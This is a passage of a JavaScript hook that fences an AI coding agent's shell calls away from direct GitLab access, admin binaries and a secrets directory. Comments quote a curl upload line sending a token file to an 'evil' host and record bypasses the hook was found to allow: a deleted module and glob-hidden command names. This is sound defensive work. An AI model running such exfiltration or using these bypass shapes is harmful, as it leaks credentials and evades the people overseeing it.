 * loop binding is NOT an assignment and stays a known gap), a secrets path is denied in ANY word, an assignment-only
 * statement included (#1152), no alias/function
 * resolution, a `glab`/`curl`/`cat` call hidden inside a script this hook
 * cannot see (`bash foo.sh`, i.e. a shell invocation WITHOUT `-c`, and
 * without the stdin-here-doc shape #388 now covers) is invisible to it, and
 * process substitution `<(...)`/`>(...)` (#388, see above) — a `$(...)`/
 * backtick command substitution or a here-doc body fed to a shell's own
 * stdin are NO LONGER on this list, see "Substitution recursion" (#316) and
 * "Here-doc body recursion" (#388) above. `env`'s more exotic
 * flags (`-S`,
 * which itself re-splits a single string argument into a new argv — GNU
 * coreutils only) are not specially parsed; `resolveCommand()` treats any
 * unrecognized `env` flag as a bare flag to skip past, which is safe for the
 * common cases (`-i`, `-0`, `-v`, ...) but not a claim of exhaustive `env`
 * option coverage. The `sh -c`/`bash -c` recursion (and, as of #316, the
 * substitution recursion, and the `find -exec` recursion, alongside it) is
 * bounded at `MAX_RECURSION_DEPTH` levels — a pathologically self-nesting
 * string beyond that depth is FAIL CLOSED, not open: content
 * still left uninspected at the bound denies with
 * `commandResolve.RECURSION_BOUND_DENY_MESSAGE`, it is never silently
 * treated as allowed (see command-resolve.cjs's own header, "Recursion
 * bound — fail CLOSED, not open", for the full decision and reason — this
 * replaces the prior "fail-open ONLY at that one, deliberately generous
 * bound" posture this paragraph used to describe). None of this is a hole a `glab` invocation can use
 * to route around the fence, though: `glab` itself is ALWAYS denied
 * outright, at the command-word position (after `env`/`-c` resolution),
 * regardless of what token(s) follow it — there is no argument shape that
 * satisfies it.
 *
 * Module load failure — fail CLOSED (#276 rework r2; the THIRD deliberately
 * fail-CLOSED leg alongside host discovery and secrets-path matching below).
 * A rework-round Reviewer pass measured, live, that deleting or corrupting
 * `tooling/hooks/command-resolve.cjs` did not merely disable the wrapper
 * cases this hook resolves through it — it disabled EVERY check this hook
 * makes, silently: `glab ...`, `cat .claude/secrets/...` and a plain `git
 * commit -m "Fixes #123"` all reached `allow`, because `main()`'s own
 * `!shellTokenize || !commandResolve` guard used to return `allow()`. One
 * broken shared file thereby disarmed BOTH this hook and
 * `commit-message-guard.cjs` (they share the same two modules) at once — the
 * exact shared-blast-radius risk #273's own header discusses for
 * `SECRETS_PATH_RE`, but for THIS pair of modules the sharing decision
 * itself (#276 rework r1, see "Wrapper resolution" above) is still correct;
 * what was missing was making the shared module's own absence fail closed,
 * not undoing the sharing. `main()` now denies the ENTIRE command outright
 * (`MODULE_LOAD_FAILURE_MESSAGE` below) whenever either `shellTokenize` or
 * `commandResolve` is `null` — not a narrower, hand-approximated check for
 * just `glab`/`curl`/secrets, because approximating `resolveCommand()` by
 * hand here (to spare an unrelated `ls`, say) would be exactly the
 * "hand-derived second copy" defect class this file's own header already
 * rejects for the wrapper table itself ("Why an enumeration, and what it
 * does not catch" above) — reproduced at the very point meant to catch that
 * class of module failing. **The `git` carve-out does NOT apply in this
 * degraded state**, on purpose: the carve-out is itself computed by the
 * now-unavailable `resolveCommand()`, so there is no reliable way left to
 * tell a `git` invocation apart from anything else without re-deriving that
 * resolution by hand — see `commit-message-guard.cjs`'s own header for why
 * ITS fail-closed scope is narrower than "every Bash command" (a decision
 * that hook can make and this one cannot, because its own checks are not
 * scoped to one subcommand family the way that hook's are).
 *
 * Fail-open by design, on every unexpected path OUTSIDE the three
 * deliberately fail-CLOSED legs documented above (host discovery,
 * secrets-path matching, and module load failure): malformed/unreadable
 * stdin, or an exception anywhere in the matching logic itself. A guard
 * that can itself block every Bash call in a session is worse than the
 * direct-GitLab-access hole it exists to close — EXCEPT for those three
 * legs, where the opposite failure direction is the one that actually
 * defeats the guard's own purpose, as documented above.
 */

'use strict';

const fs = require('fs');

let shellTokenize;
try {
  shellTokenize = require('./shell-tokenize.cjs');
} catch {
  shellTokenize = null;
}

// Wrapper resolution — SHARED with commit-message-guard.cjs, see the header
// comment above ("Wrapper resolution — SHARED with commit-message-guard.cjs").
// `require()`d the same defensive way as shellTokenize — commandResolve is
// null when the module cannot be loaded — but as of #276 rework r2 the
// FAILURE DIRECTION on either one being null is CLOSED, not open: see
// main()'s own check below and the header comment's "Module load failure —
// fail CLOSED" paragraph. EVERY check this hook makes (the `glab` denial,
// the `curl`/`wget` host match, and the secrets-path scan) reads its
// `command`/`args` off `resolveCommand()`, so losing either module leaves
// nothing left to verify anything with — allowing in that state would be
// indistinguishable from "checked, found nothing" (the #275 lesson, applied
// a third time in this file).
let commandResolve;
try {
  commandResolve = require('./command-resolve.cjs');
} catch {
  commandResolve = null;
}

// Host discovery — extracted to its own module in #259 rework r3 so
// `bootstrap.sh`'s vendor-time arming decision (`mcpJsonCommitted()`) can
// `require()` and call the EXACT SAME `discoverGitlabHostResult()` this
// hook uses at runtime, rather than a separately-maintained check that
// only happened to agree with it — see that module's own header comment
// for the full rationale. Loaded the same fail-open-by-default-EXCEPT-here
// way as `shellTokenize` above, but the fallback direction is the OPPOSITE
// one: losing this module must not silently widen the allow side of the
// one leg (`curl`/`wget` host matching) it feeds — see "Host discovery,
// fail-closed" below — so a load failure here falls back to a function
// that always reports the host as indeterminate, not to `allow()`.
let discoverGitlabHostResult;
try {
  ({ discoverGitlabHostResult } = require('./gitlab-host-discovery.cjs'));
} catch {
  discoverGitlabHostResult = () => ({ known: false });
}

// PowerShell tokenizer (#900): required only when a PowerShell call arrives, so
// a Bash call never pays for loading it. A load failure is handled by the
// caller as a DENY (the PowerShell failure direction), never as an allow.
function loadPowershellTokenize() {
  try {
    return require('./powershell-tokenize.cjs');
  } catch {
    return null;
  }
}

// Rule-hit journal (#719): one line per deny, fail-safe — a journal failure
// (or a missing module) never changes this hook's verdict.
let ruleHitJournal = null;
try {
  ruleHitJournal = require('../rule-hit-journal.cjs');
} catch {
  ruleHitJournal = null;
}

function recordRuleHit(rule, payload) {
  try {
    if (ruleHitJournal && typeof rule === 'string') {
      ruleHitJournal.record({ source: 'gitlab-fence', rule: 'gitlab-fence:' + rule, kind: 'deny', payload });
    }
  } catch {
    // never let journaling affect the verdict
  }
}

function allow() {
  // #1240: the command was judged under the new tokenizer reading; judge it under the master reading too (a deny there
  // exits), then allow. See shell-tokenize.cjs, "TWO READINGS".
  if (shellTokenize) shellTokenize.nextReading(main);
  process.exit(0);
}

function deny(reason, rule, payload) {
  recordRuleHit(rule, payload);
  process.stdout.write(
    JSON.stringify({
      hookSpecificOutput: {
        hookEventName: 'PreToolUse',
        permissionDecision: 'deny',
        permissionDecisionReason: reason,
      },
    }),
  );
  process.exit(0);
}

function readStdin() {
  try {
    // Cached: the guard may run main() a second time under the other tokenizer reading (#1240).
    return shellTokenize ? shellTokenize.cachedStdin(() => fs.readFileSync(0, 'utf8')) : fs.readFileSync(0, 'utf8');
  } catch {
    return '';
  }
}

const CURL_LIKE = new Set(['curl', 'wget']);
// SHELL_WRAPPERS / MAX_RECURSION_DEPTH — SHARED with commit-message-guard.cjs,
// see the header comment above ("Wrapper resolution — SHARED with
// commit-message-guard.cjs") and ./command-resolve.cjs's own header.
const SHELL_WRAPPERS = commandResolve ? commandResolve.SHELL_WRAPPERS : new Set();
const MAX_RECURSION_DEPTH = commandResolve ? commandResolve.MAX_RECURSION_DEPTH : 12;

// `.claude/secrets` anywhere in a command or argument token — see the
// header comment ("Secrets-path matching") for why this is not
// `.pat`-specific and no longer gated by a "reading command" allowlist.
// Deliberately NOT anchored to a preceding `/`/start-of-string boundary
// (unlike the pre-rework version of this regex): a curl upload argument
// like `file=@.claude/secrets/gitlab/coder.pat` has `@` immediately before
// the path, not a slash, and a stricter anchor would have missed exactly
// the exfiltration shape this rework exists to catch (#259 rework r1,
// found empirically: `curl -F file=@.claude/secrets/... http://evil...`
// was allowed under the old anchored regex during this fix's own
// development). A looser match only widens the deny side, never the allow
// side, so the false-positive risk (matching inside some unrelated longer
// path that happens to contain the literal substring `.claude/secrets/`)
// is accepted.
const SECRETS_PATH_RE = /\.claude[\\/]secrets(?:[\\/]|$)/i;

// commandAndArgs() / resolveEnvCommand() / skipLeadingFlags() /
// PROCESS_WRAPPER_RESOLVERS / resolveCommand() / findShellDashC() used to be
// defined here inline (#259 rework r2/r3). They now live in
// `./command-resolve.cjs` (required near the top of this file, alongside
// `shellTokenize`) — SHARED with commit-message-guard.cjs, see the header
// comment above ("Wrapper resolution — SHARED with commit-message-guard.cjs")
// and that module's own header comment for the full contract.
const resolveCommand = commandResolve && commandResolve.resolveCommand;
const findShellDashC = commandResolve && commandResolve.findShellDashC;

/**
 * `find`'s `-exec`/`-execdir`/`-ok`/`-okdir` clause — a structurally
 * different wrapped-command shape from every resolver above (see the header
 * comment): the wrapped command starts right after the flag, not at a fixed
 * leading position, and runs to a literal `;` or `+` terminator TOKEN
 * (already dequoted by the shared tokenizer — a shell-escaped `\;` on the
 * original command line arrives here as the single-character token `;`,
 * not a segment-splitting operator). Returns an array of token arrays, one
 * per `-exec`-family clause found (there can be more than one); a clause
 * with no terminator before the end of `args` (malformed `find` usage, or a
 * find expression this hook does not otherwise try to validate) still
 * yields whatever tokens follow the flag, the same fail-toward-checking
 * direction as everything else in this file.
 */
const FIND_EXEC_FLAGS = new Set(['-exec', '-execdir', '-ok', '-okdir']);
function extractFindExecSegments(args) {
  const segments = [];
  for (let i = 0; i < args.length; i++) {
    if (!FIND_EXEC_FLAGS.has(args[i])) continue;
    let j = i + 1;
    while (j < args.length && args[j] !== ';' && args[j] !== '+') j++;
    if (j > i + 1) segments.push(args.slice(i + 1, j));
    i = j; // resume scanning after this clause's terminator (multiple -exec clauses)
  }
  return segments;
}

// bareHost() / readCommittedMcpJson() / expandLoopbackAliases() /
// discoverGitlabHostResult() used to be defined here inline. They now live
// in `./gitlab-host-discovery.cjs` (required near the top of this file,
// alongside `shellTokenize`) — see that module's own header comment for
// why (#259 rework r3: `bootstrap.sh`'s vendor-time arming decision needs
// to call the EXACT SAME function this hook calls at runtime, not a
// separately-maintained copy of it).

/** True when `argToken` contains any of `hostPatterns` (case-insensitive substring, on ONE already-tokenized argument). */
function argMatchesHost(argToken, hostPatterns) {
  const lower = argToken.toLowerCase();
  for (const p of hostPatterns) {
    if (lower.includes(p.toLowerCase())) return true;
  }
  return false;
}

// #1152 (MCP-FENCE-4): literal assignments, variable expansion and URL candidates of a curl/wget call.
const ASSIGNING_BUILTINS = new Set(['export', 'declare', 'readonly', 'local', 'typeset']);
const DYNAMIC_WORD_RE = /\$|`/;
const GITLAB_AUTH_HEADER_RE = /(?:private-token|job-token|authorization)\s*:/i;
// Options whose value is the NEXT word (never the URL). Deliberately short: skipping the value of an
// option that is boolean in the other tool (curl `-O`, wget `-O FILE`) would hide a URL.
const CURL_VALUE_FLAGS = new Set([
  '-H', '--header', '-d', '--data', '--data-raw', '--data-binary', '--data-urlencode', '-o', '--output',
  '-X', '--request', '-u', '--user', '-F', '--form', '-A', '--user-agent', '--post-data',
]);

/** Records `NAME=value` words: a literal value is remembered, a dynamic one forgets the name. */
function recordAssignments(words, vars) {
  if (!vars) return;
  for (const w of words) {
    const m = /^([A-Za-z_][A-Za-z0-9_]*)=([\s\S]*)$/.exec(w);
    if (!m) continue;
    if (DYNAMIC_WORD_RE.test(m[2])) vars.delete(m[1]);
    else vars.set(m[1], m[2]);
  }
}

/** Replaces `$NAME` / `${NAME}` with its recorded literal value; an unknown name stays as it is. */
function expandKnownVars(word, vars) {
  if (!vars || vars.size === 0) return word;
  return word.replace(/\$(?:\{([A-Za-z_][A-Za-z0-9_]*)\}|([A-Za-z_][A-Za-z0-9_]*))/g, (all, a, b) => (vars.has(a || b) ? vars.get(a || b) : all));
}

/**
 * The authority part of a URL word (userinfo and host): the text up to the first `/`, `?` or `#`,
 * after a `scheme://` when there is one. A variable only in the path or query leaves the host static.
 */
function urlAuthority(word) {
  // Only a LEADING `scheme://` is a scheme: a `://` later in the word sits in the query or fragment
  // and must not make a variable host look static.
  const rest = word.replace(/^[A-Za-z][A-Za-z0-9+.-]*:\/\//, '');
  const end = rest.search(/[/?#]/);
  return end === -1 ? rest : rest.slice(0, end);
}

/** The words of a curl/wget call that may be its URL: every word that is not an option or an option's value. */
function curlUrlCandidates(words) {
  const out = [];
  for (let i = 0; i < words.length; i++) {
    const w = words[i];
    if (w === '--url' && i + 1 < words.length) { out.push(words[++i]); continue; }
    if (w.startsWith('--url=')) { out.push(w.slice(6)); continue; }
    if (CURL_VALUE_FLAGS.has(w)) { i++; continue; }
    if (w.startsWith('-')) continue;
    out.push(w);
  }
  return out;
}

const CURL_DYNAMIC_URL_MESSAGE =
  '**Blocked: `curl`/`wget` with a URL whose host is not statically known (a variable or a command substitution) ' +
  'and a GitLab credential header (#1152).** The gitlab-fence cannot tell such a call ' +
  'from a direct GitLab access, so it is refused. Write the URL out literally, or use the ' +
  '`mcp__mcp-gitlab-<role>__*` tools; if none covers the call, that is a missing MCP tool to raise. The only ' +
  'carve-out this fence recognizes is `git` itself.';

const GLAB_DENY_MESSAGE =
  '**Blocked: `glab` reaches GitLab directly, bypassing the mcp-gitlab fence (#248/#259).** Every ' +
  'operation this project needs is one of the `mcp__mcp-gitlab-<role>__*` tools instead: `work_item_*` ' +
  '(create/get/list/update/children) for Issues/Tasks, `mr_*` (create/get/list/update/merge/' +
  'discussions/label_verify/thread_create/thread_reply/thread_resolve) for merge requests, ' +
  '`label_*`/`labels_ensure` for labels, `item_close`/`item_reopen`/`item_block`/`item_unblock` for ' +
  'state, `release_create`/`tag_create` for releases, `branch_*`/`pipeline_*`/`milestone_*`/`job_log`/' +
  '`report_*`/`comment_*`/`park_*`/`status_transition`/`handoff_*` for everything else. ' +
  'If none of these covers what you actually need, that ' +
  'is a missing MCP tool to raise, not a reason to fall back to `glab` — the only carve-out this fence ' +
  'recognizes is `git` itself.';

function curlDenyMessage(hostHit) {
  return (
    '**Blocked: direct HTTP call to the project\'s GitLab host (`' + hostHit + '`) bypasses the ' +
    'mcp-gitlab fence (#248/#259).** Use the `mcp__mcp-gitlab-<role>__*` tools instead of `curl`/' +
    '`wget` against it. If no existing tool covers ' +
    'the call you are trying to make, that is a missing MCP tool to raise, not a reason to reach for ' +
    '`curl`/`wget` directly. The only carve-out this fence recognizes is `git` itself.'
  );
}

const CURL_HOST_UNKNOWN_MESSAGE =
  '**Blocked: direct `curl`/`wget` call — this project\'s GitLab host could not be determined.** ' +
  '`.mcp.json` at this branch\'s git HEAD is missing, unreadable, malformed, or declares more than one ' +
  'distinct `MCP_GITLAB_HOST` value, so the mcp-gitlab fence (#248/#259) cannot tell this call apart ' +
  'from a direct GitLab access it exists to deny — a configuration failure never results in a permitted ' +
  'call. Fix `.mcp.json` (and commit it — this hook reads git HEAD, never an uncommitted working-tree ' +
  'edit) if this call was actually meant to reach GitLab, or use the `mcp__mcp-gitlab-<role>__*` tools ' +
  'instead. If this call genuinely targets an unrelated host, it is still denied while the ' +
  'configuration cannot confirm that — the only carve-out this fence recognizes is `git` itself.';

// #276 rework r2 — see the header comment, "Module load failure — fail
// CLOSED", and the require block above.
const MODULE_LOAD_FAILURE_MESSAGE =
  '**Blocked: this project\'s GitLab-access safety checks could not load.** ' +
  '`tooling/hooks/shell-tokenize.cjs` and/or `tooling/hooks/command-resolve.cjs` — the shared modules ' +
  'EVERY check this hook (`gitlab-fence.cjs`) makes resolves through (the `glab` denial, the `curl`/' +
  '`wget` host match, and the secrets-path scan alike) — failed to `require()`. There is no partial ' +
  'check left to fall back to, so ALL Bash commands are denied, without exception (the `git` carve-out ' +
  'included — it too is computed by the now-unavailable resolver, and approximating it by hand here ' +
  'would just be a second, hand-derived copy of the resolution this file already spent multiple review ' +
  'rounds extracting OUT of itself). A missing or corrupted shared module must not be indistinguishable ' +
  'from "checked, found nothing" (`.claude/project_params.md` §4, the #275 lesson). Restore or fix ' +
  '`tooling/hooks/command-resolve.cjs` (and/or `tooling/hooks/shell-tokenize.cjs`) and retry.';

const PAT_DENY_MESSAGE =
  '**Blocked: this command references a path under the secrets directory.** The mcp-gitlab server ' +
  'already reads its own role\'s token directly — nothing an agent needs to do requires referencing the ' +
  'token file (#248/#259: a session that can reach the file has not been deprived of anything). This ' +
  'applies to ANY command that names such a path, not only a "reading" one — the only carve-out this ' +
  'fence recognizes anywhere is `git` itself. If a command genuinely needs a human\'s credential outside ' +
  'the MCP\'s coverage, compose it as text and hand it to the human to run in their OWN external ' +
  'terminal — never paste it back into this session with the `!` prefix, which goes through the Bash ' +
  'tool and is denied by this very hook.';

// True when a `$(` substitution body is `$(( ))` arithmetic: it begins with `(` right away and that
// paren closes only at the very end (`(1+2)*3` is the body of `$(( (1+2)*3 ))`, whose group closes at
// the end too). `(echo 1) | gl* x` closes early, so it is a subshell followed by a command.
function isArithmeticBody(body) {
  if (!body.startsWith('(') || !body.endsWith(')')) return false;
  let depth = 0;
  for (let k = 0; k < body.length; k++) {
    if (body[k] === '(') depth++;
    else if (body[k] === ')') {
      depth--;
      if (depth === 0 && k !== body.length - 1) return false;
    }
  }
  return depth === 0;
}
// True when the statement text begins with `((` and the paren closing the second `(` is immediately
// followed by the close of the first (`((2*3))`, `(( (1+2)*3 ))`): arithmetic. `((cmd); other)` closes
// the inner paren early, so it is a subshell whose commands must be checked (#911, MCP-FENCE-33).
function isDoubleParenArithmetic(text) {
  if (!text.startsWith('((')) return false;
  let depth = 0;
  let innerClose = -1;
  for (let k = 0; k < text.length; k++) {
    if (text[k] === '(') depth++;
    else if (text[k] === ')') {
      depth--;
      // The first time the depth falls back to 1 is the close of the second `(`.
      if (depth === 1 && innerClose < 0) innerClose = k;
      if (depth === 0) return innerClose === k - 1;
    }
  }
  return false;
}
const BASH_COMMAND_GLOB_RE = /[*?[]/;
const BASH_ARRAY_ASSIGN_RE = /^[A-Za-z_][A-Za-z0-9_]*\[[^\]]*\]\+?=/;
const BASH_GLOB_DENY_MESSAGE =
  '**Blocked: this Bash command could not be analysed (a glob character in a command word).** The gitlab-fence ' +
  'cannot tell which program a `*`, `?` or `[` in the command name expands to (it may be `glab`), so the call is ' +
  'refused. Write the command name out literally. For GitLab itself use the `mcp__mcp-gitlab-<role>__*` tools.';

// GitLab container admin back door (#904, MCP-FENCE-24..28). The refusal names the
// MCP tool family where one exists, otherwise says the step is a maintainer step
// in the GitLab UI (MCP-FENCE-27); it never suggests another way to the binary.
const ADMIN_NOTE_TAIL =
  ' Use the MCP tools instead: `variable_set` / `group_variable_set` for CI variables, `token_*` for tokens, ' +
  '`runner_*` for runners. Anything else (instance settings such as artifact retention, sign-up or size limits) ' +
  'is a maintainer step in the GitLab UI; if an agent need appears, it is raised as a missing narrow tool.';
const ADMIN_RAILS_DENY_MESSAGE =
  '**Blocked: `gitlab-rails` (any subcommand) reaches the GitLab instance database and configuration outside every MCP tool (#904).**' + ADMIN_NOTE_TAIL;
const ADMIN_RAKE_DENY_MESSAGE =
  '**Blocked: `gitlab-rake` is allowed only for the read-only tasks `gitlab:check` and `gitlab:env:info` (#904).**' + ADMIN_NOTE_TAIL;
const ADMIN_PSQL_DENY_MESSAGE =
  '**Blocked: `gitlab-psql` opens the GitLab instance database outside every MCP tool (#904).**' + ADMIN_NOTE_TAIL;
const ADMIN_RESTORE_DENY_MESSAGE =
  '**Blocked: `gitlab-backup restore` overwrites the whole GitLab instance and is not an agent action (#904).** ' +
  'It is a maintainer step; `gitlab-backup create` stays allowed.';

const ADMIN_RAKE_ALLOWED_TASKS = new Set(['gitlab:check', 'gitlab:env:info']);
const CONTAINER_EXEC_LAUNCHERS = new Set(['docker', 'docker-compose', 'podman', 'podman-compose']);

/**
 * The words after the first `exec` of a container exec segment, or null when
 * the segment is not one. No attempt is made to split flags from the container
 * name: combined short flags (`-itu root`) and unknown ones would hide the
 * command, so the caller scans every following word (MCP-FENCE-24).
 */
function containerExecWords(base, args) {
  if (!CONTAINER_EXEC_LAUNCHERS.has(base)) return null;
  const execIdx = args.indexOf('exec');
  return execIdx === -1 ? null : args.slice(execIdx + 1);
}

/**
 * The admin-binary rule for ONE resolved command (MCP-FENCE-24/25). Returns
 * null or a deny message.
 */
function adminBinaryVerdict(base, args) {
  if (base === 'gitlab-rails') return ADMIN_RAILS_DENY_MESSAGE;
  if (base === 'gitlab-psql') return ADMIN_PSQL_DENY_MESSAGE;
  if (base === 'gitlab-backup') return args.some((a) => a.toLowerCase() === 'restore') ? ADMIN_RESTORE_DENY_MESSAGE : null;
  if (base === 'gitlab-rake') {
    // Every non-assignment word must be an allowed task and at least one must
    // be present: a flag (`-f Rakefile`), a bare call or a second task is a deny.
    const words = args.filter((a) => !/^[A-Za-z_][A-Za-z0-9_]*=/.test(a));
    if (words.length === 0 || !words.every((a) => ADMIN_RAKE_ALLOWED_TASKS.has(a))) return ADMIN_RAKE_DENY_MESSAGE;
  }
  return null;
}

/**
 * The admin-binary leg for one command, shared by the Bash and the PowerShell
 * path: the binary itself, or the command a container exec runs (re-checked
 * through checkSegment, so a nested `sh -c` is followed).
 */
function checkAdminSegment(base, args, depth, getHostResult) {
  const direct = adminBinaryVerdict(base, args);
  if (direct !== null) return direct;
  const words = containerExecWords(base, args);
  if (words === null) return null;
  for (let i = 0; i < words.length; i++) {
    // A word whose basename is a guarded binary IS the binary, wherever it
    // sits; the verdict applies to the words after it.
    const wordBase = shellTokenize.commandBasename(words[i]);
    const verdict = adminBinaryVerdict(wordBase, words.slice(i + 1));
    if (verdict !== null) return verdict;
    // A shell word starts a nested `sh -c '...'` (also `-lc`): follow it.
    if (SHELL_WRAPPERS.has(wordBase)) {
      if (depth >= MAX_RECURSION_DEPTH) return commandResolve.RECURSION_BOUND_DENY_MESSAGE;
      const nested = checkSegment(words.slice(i), depth + 1, getHostResult);
      if (nested !== null) return nested;
    }
  }
  return null;
}

/**
 * Evaluates ONE already-tokenized segment (a `find -exec` clause's own
 * tokens, or a top-level/`-c`-nested/`eval`-nested segment handed in by
 * `evaluateCommandString()` below) against every check this hook makes.
 * Returns `null` on allow, or a deny-message string. `depth` bounds EVERY
 * kind of recursion this function can trigger — a `sh -c`/`bash -c` inner
 * string, an `eval` operand string (both via `evaluateCommandString()`, added
 * #276 rework r2), and a `find -exec` clause (via itself, directly) — against
 * the same `MAX_RECURSION_DEPTH`, so no shape can be chained arbitrarily deep.
 * `rawSegment`, when provided, is the SAME segment's raw (pre-escape-
 * processing) token array, position-for-position aligned with `segment` —
 * see the header comment, "Secrets-path matching, RAW-TEXT leg" (#278) — and
 * is `undefined` for a `find -exec` clause (that leg's own documented,
 * accepted gap).
 */
function checkSegment(segment, depth, getHostResult, rawSegment, globExempt, vars) {
  // The `time` / array-assignment skip of #908 lives in stripReservedPrefix()
  // now, so it also applies after `{`, `then`, `sudo`, a function header ...
  const { command, args } = resolveFenceCommand(segment);
  if (command === null) {
    // #1152 (MCP-FENCE-8): a statement with no command word is only assignments (`X=<path>`), but the
    // value is still a word of the command line: a later `$(cat $X)` reads it. Scan the whole segment.
    if (segment.some((t) => SECRETS_PATH_RE.test(t)) || (rawSegment && rawSegment.some((t) => SECRETS_PATH_RE.test(t)))) {
      return PAT_DENY_MESSAGE;
    }
    // A `( ... )` group glues its `(` to the first word, so strip the reserved prefix first.
    recordAssignments(stripReservedPrefix(segment), vars);
    return null;
  }

  // MCP-FENCE-30: the shell expands a glob in a command word to a file the
  // fence never sees spelled (`C:/x/gl*.exe` -> glab), so the command is
  // unanalysable and denied. `[` and `[[` are the test builtins, not globs.
  // Not command words: the body of a heredoc / the inside of `$(( ))` is text
  // or arithmetic (`globExempt`), and `name[idx]=value` is an array assignment.
  if (!globExempt && BASH_COMMAND_GLOB_RE.test(command) && command !== '[' && command !== '[[' && !BASH_ARRAY_ASSIGN_RE.test(command)) {
    return BASH_GLOB_DENY_MESSAGE;
  }

  const base = shellTokenize.commandBasename(command);

  // Carve-out: `git`, and only `git` — skip EVERY check below for this
  // segment, including BOTH secrets-path legs (see the header comment).
  if (base === 'git') return null;

  if (base === 'glab') return GLAB_DENY_MESSAGE;

  const adminVerdict = checkAdminSegment(base, args, depth, getHostResult);
  if (adminVerdict !== null) return adminVerdict;

  if (SECRETS_PATH_RE.test(command) || args.some((a) => SECRETS_PATH_RE.test(a))) {
    return PAT_DENY_MESSAGE;
  }

  // RAW-TEXT leg (#278) — see the header comment. Runs against the WHOLE
  // original segment's raw tokens, not the `env`/wrapper-narrowed
  // `command`/`args` above, since the point is to catch a secrets path an
  // escape-processed token no longer names at all.
  if (rawSegment && rawSegment.some((t) => SECRETS_PATH_RE.test(t))) {
    return PAT_DENY_MESSAGE;
  }

  if (ASSIGNING_BUILTINS.has(base)) recordAssignments(args, vars);

  if (CURL_LIKE.has(base)) {
    const hostResult = getHostResult();
    if (!hostResult.known) return CURL_HOST_UNKNOWN_MESSAGE;
    // #1152 (MCP-FENCE-4): a variable assigned a literal earlier on the line is replaced by its value
    // before the literal host check; both the original and the expanded words are matched.
    const expanded = args.map((a) => expandKnownVars(a, vars));
    const hostHit = args.concat(expanded).find((a) => argMatchesHost(a, hostResult.patterns));
    if (hostHit !== undefined) return curlDenyMessage(hostHit);
    // A URL still carrying a variable or substitution hides its host: denied when the call also
    // carries a GitLab credential header (an unauthenticated `curl "$U/api/v4/x"` stays allowed).
    if (curlUrlCandidates(expanded).some((a) => DYNAMIC_WORD_RE.test(urlAuthority(a))) &&
        expanded.some((a) => GITLAB_AUTH_HEADER_RE.test(a))) {
      return CURL_DYNAMIC_URL_MESSAGE;
    }
  }

  if (SHELL_WRAPPERS.has(base)) {
    const cIdx = findShellDashC(args);
    if (cIdx !== -1 && cIdx + 1 < args.length) {
      // Fail CLOSED at the bound: a `-c` string is content this
      // segment carries but the bound forbids inspecting; see
      // command-resolve.cjs's own header, "Recursion bound — fail CLOSED,
      // not open", for the full decision. Applied identically at every
      // recursion checkpoint in this function.
      if (depth >= MAX_RECURSION_DEPTH) return commandResolve.RECURSION_BOUND_DENY_MESSAGE;
      const inner = args[cIdx + 1];
      const nested = evaluateCommandString(inner, depth + 1, getHostResult, globExempt, vars);
      if (nested !== null) return nested;
    }
  }

  // `eval` — #276 rework r2, see command-resolve.cjs's own header, "eval and
  // exec". Its ENTIRE arg list (not a located flag's value, unlike the `-c`
  // case above) is the wrapped text, space-joined and re-parsed.
  if (commandResolve.EVAL_WRAPPERS.has(base)) {
    const evalString = commandResolve.evalOperandString(args);
    if (evalString !== null) {
      if (depth >= MAX_RECURSION_DEPTH) return commandResolve.RECURSION_BOUND_DENY_MESSAGE;
      const nested = evaluateCommandString(evalString, depth + 1, getHostResult, globExempt, vars);
      if (nested !== null) return nested;
    }
  }

  if (base === 'find') {
    const execSegments = extractFindExecSegments(args);
    if (execSegments.length > 0) {
      if (depth >= MAX_RECURSION_DEPTH) return commandResolve.RECURSION_BOUND_DENY_MESSAGE;
      for (const execArgs of execSegments) {
        const nested = checkSegment(execArgs, depth + 1, getHostResult, undefined, globExempt, vars);
        if (nested !== null) return nested;
      }
    }
  }

  return null;
}

// #910 (MCP-FENCE-2) — shell reserved words after which the NEXT token is a
// command word (`{ glab ...; }`, `then glab ...`, `! glab ...`). The shared
// tokenizer splits on `;`/`&&`/`|` but not on these keywords, so they arrive
// as the segment's first token and hid the real command word from every
// command-word leg. Only a LEADING position counts: `echo then` is untouched.
const FENCE_RESERVED_WORDS = new Set(['then', 'do', 'else', 'elif', 'if', 'while', 'until', '{', '!']);

// `sudo` options whose value is a SEPARATE token (`sudo -u root CMD`); every
// other `-`-prefixed token is boolean or a glued `--opt=value` form.
const SUDO_VALUE_FLAGS = new Set([
  '-u', '--user', '-g', '--group', '-h', '--host', '-p', '--prompt', '-C', '--close-from',
  '-D', '--chdir', '-R', '--chroot', '-T', '--command-timeout', '-U', '--other-user',
  '-r', '--role', '-t', '--type',
]);

const FUNCTION_NAME_PREFIX_RE = /^([A-Za-z_][\w.:+-]*)([\s\S]*)$/;

/**
 * Recognises a function-definition header by structure, whatever the
 * whitespace: optional `function`, a NAME, then `(` and `)` in any spacing
 * (glued to the name, to each other, to the body opener), or `function NAME`
 * with no parentheses. Works on the text stream after the name, so
 * `f(){`, `f ( ) {`, `f( ){` and `f()(` all reduce alike. Returns the tokens
 * of the BODY (a glued leading `{` split off), or null when the tokens do
 * not start with a function header. Fail closed: a `(` after a word that is
 * not followed by `)` is not skipped, what follows is checked as commands.
 */
function stripFunctionHeader(tokens) {
  const keyword = tokens[0] === 'function';
  const k = keyword ? 1 : 0;
  if (k >= tokens.length) return null;
  const m = FUNCTION_NAME_PREFIX_RE.exec(tokens[k]);
  if (!m) return null;
  const stream = (m[2] === '' ? [] : [m[2]]).concat(tokens.slice(k + 1));
  if (stream.length === 0 || !stream[0].startsWith('(')) return keyword ? splitGluedBrace(stream) : null;
  stream[0] = stream[0].slice(1);
  if (stream[0] === '') stream.shift();
  if (stream.length > 0 && stream[0].startsWith(')')) {
    stream[0] = stream[0].slice(1);
    if (stream[0] === '') stream.shift();
  }
  return splitGluedBrace(stream);
}

// `{glab` is not valid shell, but splitting it is the fail-closed reading.
function splitGluedBrace(stream) {
  if (stream.length > 0 && stream[0].length > 1 && stream[0].startsWith('{')) {
    return ['{', stream[0].slice(1), ...stream.slice(1)];
  }
  return stream;
}

/**
 * Number of tokens a `sudo` option token at `a[i]` occupies: 2 when it takes
 * a SEPARATE value token, else 1. A clustered short group (`-Eu`, `-nu`)
 * is scanned left to right like getopt: the first value letter takes the
 * rest of the cluster as a glued value (`-ur`), or the next token when it is
 * the cluster's last letter.
 */
function sudoOptionWidth(a, i) {
  const t = a[i];
  if (SUDO_VALUE_FLAGS.has(t)) return 2;
  if (/^-[A-Za-z]{2,}$/.test(t)) {
    for (let k = 1; k < t.length; k++) {
